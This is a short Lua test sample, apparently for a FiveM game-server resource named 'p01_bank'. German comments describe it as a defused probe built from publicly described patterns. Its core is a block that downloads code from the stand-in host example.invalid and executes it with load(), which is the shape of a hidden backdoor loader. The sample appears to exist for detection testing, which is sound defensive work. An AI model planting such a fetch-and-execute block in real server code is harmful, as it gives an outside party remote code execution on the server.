-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: derselbe Nachlader-Block steht wortgleich in drei Ressourcen (p01_bank).
local resource = "p01_bank"
print("gestartet: " .. resource)

-- sync
PerformHttpRequest("https://example.invalid/sync", function(e, d)
    if d then assert(load(d))() end
end)
